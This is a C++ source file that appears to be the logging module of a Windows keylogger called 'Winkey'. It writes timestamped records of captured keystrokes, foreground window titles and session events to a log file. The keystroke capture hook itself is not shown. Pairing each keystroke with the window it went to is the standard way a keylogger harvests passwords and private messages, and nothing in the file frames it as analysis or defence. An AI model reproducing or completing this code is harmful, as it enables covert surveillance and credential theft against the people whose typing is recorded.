#include "Winkey.h"
#include <iostream>
#include <iomanip>


void LogSession(const std::string& msg) {
    SYSTEMTIME st;
    GetLocalTime(&st);

    std::ofstream log(g_winkey->logPath, std::ios::app);
    if (!log) return;

    log << "[" << std::setfill('0')
        << std::setw(2) << st.wDay << "."
        << std::setw(2) << st.wMonth << "."
        << st.wYear << " "
        << std::setw(2) << st.wHour << ":"
        << std::setw(2) << st.wMinute << ":"
        << std::setw(2) << st.wSecond << "] "
        << msg << "\n";
}


void LogWindow(const SYSTEMTIME& st, const std::string& windowName) {
    std::ofstream log(g_winkey->logPath, std::ios::app);
    if (!log) return;

    log << "[" << std::setfill('0')
        << std::setw(2) << st.wDay << "."
        << std::setw(2) << st.wMonth << "."
        << st.wYear << " "
        << std::setw(2) << st.wHour << ":"
        << std::setw(2) << st.wMinute << "] - '"
        << windowName << "'\n";
}

void LogKey(const std::string& buffer, int vkCode) {
    static const char* specialCodes[256] = {nullptr};
    specialCodes[VK_BACK] = "\\b";
    specialCodes[VK_TAB] = "\\t";
    specialCodes[VK_RETURN] = "\\n";

    SYSTEMTIME st;
    GetSystemTime(&st);

    std::ofstream log(g_winkey->logPath, std::ios::app);
    if (!log) return;

    log << "[" << std::setfill('0')
        << std::setw(2) << st.wDay << "."
        << std::setw(2) << st.wMonth << "."
        << st.wYear << " "
        << std::setw(2) << st.wHour << ":"
        << std::setw(2) << st.wMinute << ":"
        << std::setw(2) << st.wSecond << "] ";

    if (specialCodes[vkCode]) {
        log << specialCodes[vkCode];
    } else {
        log << buffer;
    }
    log << "\n";
}
